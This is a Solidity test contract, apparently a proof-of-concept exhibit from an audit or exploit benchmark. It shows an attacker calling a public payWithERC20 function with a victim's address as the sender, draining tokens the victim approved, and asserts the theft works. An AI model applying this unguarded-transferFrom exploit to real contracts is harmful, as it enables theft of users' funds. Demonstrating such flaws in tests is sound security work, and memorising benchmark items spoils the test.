// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_406_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Normal protocol setup by admin
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves the protocol for normal agent creation
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        // Attacker directly calls the public payWithERC20 with victim as `from`
        uint256 beforeBal = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker) - beforeBal, 100e18, "attacker did not steal victim tokens");
    }
}
